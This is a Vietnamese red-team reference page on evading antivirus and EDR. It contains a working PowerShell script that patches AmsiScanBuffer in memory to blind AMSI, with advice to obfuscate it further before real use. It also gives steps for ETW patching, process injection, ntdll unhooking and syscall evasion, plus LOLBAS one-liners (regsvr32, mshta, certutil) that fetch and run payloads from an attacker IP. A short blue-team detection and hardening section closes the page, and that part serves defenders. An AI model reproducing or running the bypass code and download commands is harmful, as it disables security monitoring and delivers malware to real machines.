---
description: "Kỹ thuật Né tránh Hệ thống Phòng thủ (AV/EDR Evasion - MITRE ATT&CK TA0005): AMSI & ETW Patching, Shellcode Encryption & Process Injection, Direct/Indirect Syscalls, Unhooking và LOLBAS."
---

# AV / EDR & AMSI Evasion

Các giải pháp **AV/EDR** hiện đại không chỉ dựa vào chữ ký tĩnh (Hash/Strings) mà còn giám sát sâu hành vi thời gian thực thông qua **AMSI**, **ETW**, **User-Mode API Hooking** trên `ntdll.dll` và **Kernel Callbacks**.

---

## 1. Các Lớp Giám sát của AV / EDR Hiện đại

| Lớp giám sát | Cơ chế hoạt động | Kỹ thuật né tránh tương ứng |
| :--- | :--- | :--- |
| **Static & Heuristic Analysis** | Quét hash SHA256, chuỗi ký tự (Strings), bảng Import (IAT) và độ hỗn loạn dữ liệu (**Entropy**). | Mã hóa XOR/AES Shellcode, làm rối mã (Obfuscation), giảm entropy bằng chuỗi từ điển hợp lệ. |
| **AMSI (Antimalware Scan Interface)** | Cho phép Windows gửi trực tiếp nội dung script PowerShell, C# (.NET Assembly), VBScript cho AV quét ngay trước khi thực thi trên bộ nhớ. | Vá hàm `AmsiScanBuffer` trong bộ nhớ `amsi.dll` hoặc làm rối cú pháp script. |
| **User-Mode API Hooking** | EDR chèn lệnh nhảy (`JMP`) vào đầu các hàm nhạy cảm trong `ntdll.dll` (`NtAllocateVirtualMemory`, `NtWriteVirtualMemory`, `NtCreateThreadEx`) để kiểm tra tham số. | **Direct Syscalls**, **Indirect Syscalls**, hoặc nạp lại bản sạch của `ntdll.dll` (**Unhooking**). |
| **ETW (Event Tracing for Windows)** | Ghi nhận telemetry chi tiết về nạp .NET assembly, cấp phát bộ nhớ và hành vi tiến trình gửi về EDR/SIEM. | Vá hàm `EtwEventWrite` trong `ntdll.dll` để vô hiệu hóa việc phát sinh sự kiện từ tiến trình hiện tại. |
| **Kernel Callbacks & Call Stack** | Giám sát tạo tiến trình/luồng ở nhân Windows và kiểm tra ngăn xếp gọi hàm (Call Stack) xem lời gọi syscall có xuất phát từ `ntdll.dll` hợp lệ hay không. | **Indirect Syscalls**, Call Stack Spoofing, Sleep Obfuscation. |

---

## 2. AMSI & ETW Bypass (`T1562.001`)

### 2.1. Vá bộ nhớ `AmsiScanBuffer` trong PowerShell
Khi chạy script PowerShell trên bộ nhớ, chuỗi phản hồi trả về kết quả `AMSI_RESULT_CLEAN` (`0x80070057` — `E_INVALIDARG`) sẽ khiến bộ máy quét bỏ qua nội dung script:

```powershell
# Kỹ thuật Memory Patching kinh điển (cần làm rối tên hàm/chuỗi trước khi chạy thực tế)
$Win32 = @"
using System;
using System.Runtime.InteropServices;
public class Win32 {
    [DllImport("kernel32")]
    public static extern IntPtr GetProcAddress(IntPtr hModule, string procName);
    [DllImport("kernel32")]
    public static extern IntPtr LoadLibrary(string name);
    [DllImport("kernel32")]
    public static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize, uint flNewProtect, out uint lpflOldProtect);
}
"@
Add-Type $Win32

$LoadLibrary = [Win32]::LoadLibrary("am" + "si.dll")
$Address = [Win32]::GetProcAddress($LoadLibrary, "Amsi" + "Scan" + "Buffer")
$p = 0
[Win32]::VirtualProtect($Address, [uint32]5, 0x40, [ref]$p)
$Patch = [Byte[]] (0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3)
[System.Runtime.InteropServices.Marshal]::Copy($Patch, 0, $Address, 6)
```

### 2.2. Vô hiệu hóa ETW (`EtwEventWrite`)
Tương tự AMSI, thay đổi byte đầu tiên của hàm `EtwEventWrite` trong `ntdll.dll` thành lệnh trả về ngay lập tức (`ret` — `0xC3` trên x64) giúp ngăn tiến trình gửi log nạp assembly .NET lên EDR.

---

## 3. Shellcode Loaders & Process Injection (`T1055`)

Thay vì lưu trực tiếp payload C2 dưới dạng `.exe` chuẩn, Red Team xuất payload dưới dạng **Raw Shellcode (`.bin`)**, mã hóa bằng **XOR / AES**, sau đó dùng một chương trình tải (**Loader**) viết bằng C/C++/C#/Nim/Rust để giải mã và thực thi trên bộ nhớ:

### 3.1. Luồng Tiêm mã Tiến trình Cổ điển (Classic Remote Process Injection)
1. **`OpenProcess`:** Mở handle tới một tiến trình hợp pháp đang chạy (ví dụ `explorer.exe`, `notepad.exe`, `svchost.exe`).
2. **`VirtualAllocEx`:** Cấp phát một vùng nhớ mới có quyền `PAGE_READWRITE` (`RW`) bên trong tiến trình đích.
3. **`WriteProcessMemory`:** Ghi Shellcode đã giải mã vào vùng nhớ vừa cấp phát.
4. **`VirtualProtectEx`:** Đổi quyền vùng nhớ từ `RW` sang `PAGE_EXECUTE_READ` (`RX`) — *tránh cấp quyền `RWX` ngay từ đầu vì rất dễ bị EDR gắn cờ*.
5. **`CreateRemoteThread` / `QueueUserAPC`:** Tạo một luồng thực thi mới trỏ tới địa chỉ đầu của vùng nhớ chứa Shellcode.

### 3.2. Các Biến thể Tiêm mã Nâng cao
* **Early Bird APC Injection:** Khởi tạo một tiến trình hợp pháp ở trạng thái tạm dừng (`CREATE_SUSPENDED`), chèn shellcode vào hàng đợi **Asynchronous Procedure Call (APC)** của luồng chính rồi gọi `ResumeThread` — giúp mã thực thi trước khi các DLL giám sát của EDR kịp gắn hook hoàn chỉnh.
* **Module Stomping:** Nạp một tệp DLL hợp pháp ít dùng vào bộ nhớ và ghi đè Shellcode vào vùng `.text` của DLL đó, giúp vùng nhớ thực thi có nguồn gốc từ một tệp hợp lệ trên ổ đĩa thay vì vùng nhớ vô danh (*Unbacked Memory*).

---

## 4. Vượt qua User-Mode API Hooking (`T1106`)

* **Unhooking `ntdll.dll`:** EDR thường đặt hook bằng cách sửa đổi vùng mã `.text` của bản sao `ntdll.dll` đang nạp trong tiến trình. Loader có thể đọc bản gốc sạch của `C:\Windows\System32\ntdll.dll` từ ổ đĩa (hoặc từ thư mục bộ nhớ `\KnownDlls\ntdll.dll`) và ghi đè lại vùng `.text` của tiến trình hiện tại để gỡ toàn bộ hook của EDR.
* **Direct & Indirect Syscalls:**
  * **Direct Syscall** (dùng công cụ *SysWhispers3* hoặc *HellsGate*): Gọi trực tiếp lệnh hợp ngữ `syscall` kèm mã số dịch vụ hệ thống (SSN) của nhân Windows mà không đi qua hàm bị hook trong `ntdll.dll`.
  * **Indirect Syscall:** Thay vì tự thực thi lệnh `syscall` ngay trong mã của Loader (dễ bị EDR phát hiện qua kiểm tra Call Stack), Loader chuẩn bị sẵn thanh ghi SSN rồi thực hiện lệnh nhảy (`JMP`) tới đúng vị trí lệnh `syscall; ret` nằm bên trong `ntdll.dll` hợp lệ.

---

## 5. Living-off-the-Land Binaries and Scripts (`LOLBAS` — `T1218`)

Lợi dụng các tệp thực thi có sẵn của Windows đã được Microsoft ký số hợp lệ để tải tệp hoặc thực thi mã độc hại:

| Công cụ hệ thống | Kỹ thuật lạm dụng tiêu biểu |
| :--- | :--- |
| **`rundll32.exe`** | Thực thi hàm xuất (Export Function) của DLL độc hại: `rundll32.exe C:\Temp\payload.dll,EntryPoint` |
| **`regsvr32.exe`** | Thực thi script COM từ xa qua tham số `/i:` (*Squiblydoo*): `regsvr32.exe /s /n /u /i:http://10.10.14.5/file.sct scrobj.dll` |
| **`mshta.exe`** | Thực thi trực tiếp mã VBScript/JScript từ tệp `.hta` cục bộ hoặc URL từ xa: `mshta.exe http://10.10.14.5/payload.hta` |
| **`certutil.exe`** | Tải tệp từ xa hoặc giải mã Base64: `certutil.exe -urlcache -split -f http://10.10.14.5/beacon.bin C:\Temp\b.bin` |
| **`msbuild.exe`** | Biên dịch và thực thi mã C# nhúng trực tiếp trong tệp dự án `.csproj` / `.xml` mà không cần gọi `csc.exe`. |

---

## Góc nhìn Phòng thủ (Blue Team Detection & Remediation)
* **Dấu hiệu hành vi:**
  * **Sysmon Event ID `8` (`CreateRemoteThread`):** Một tiến trình bất thường tạo luồng thực thi bên trong tiến trình khác (đặc biệt nhắm vào `explorer.exe`, `lsass.exe`, `svchost.exe`).
  * **Sysmon Event ID `10` (`ProcessAccess`):** Truy cập tiến trình khác với quyền cấp phát/ghi bộ nhớ (`PROCESS_VM_WRITE`, `PROCESS_VM_OPERATION`).
  * **PowerShell Script Block Logging (`Event ID 4104`):** Ghi nhận các chuỗi gọi `VirtualProtect`, `AmsiScanBuffer`, `EtwEventWrite` hoặc kỹ thuật giải mã Base64/XOR nhiều lớp.
  * **Cảnh báo bộ nhớ từ EDR / Volatility (`malfind`):** Phát hiện vùng nhớ có quyền `PAGE_EXECUTE_READWRITE` (`RWX`) hoặc vùng nhớ thực thi không gắn với tệp DLL nào trên đĩa.
* **Khắc phục:** Bật **Windows Defender Attack Surface Reduction (ASR)** và **WDAC (Windows Defender Application Control)** để chặn thực thi các tệp nhị phân không nằm trong danh sách tin cậy; bật **Constrained Language Mode** cho PowerShell; và giám sát chặt các LOLBins (`mshta.exe`, `regsvr32.exe`, `certutil.exe`) tạo kết nối mạng ra ngoài.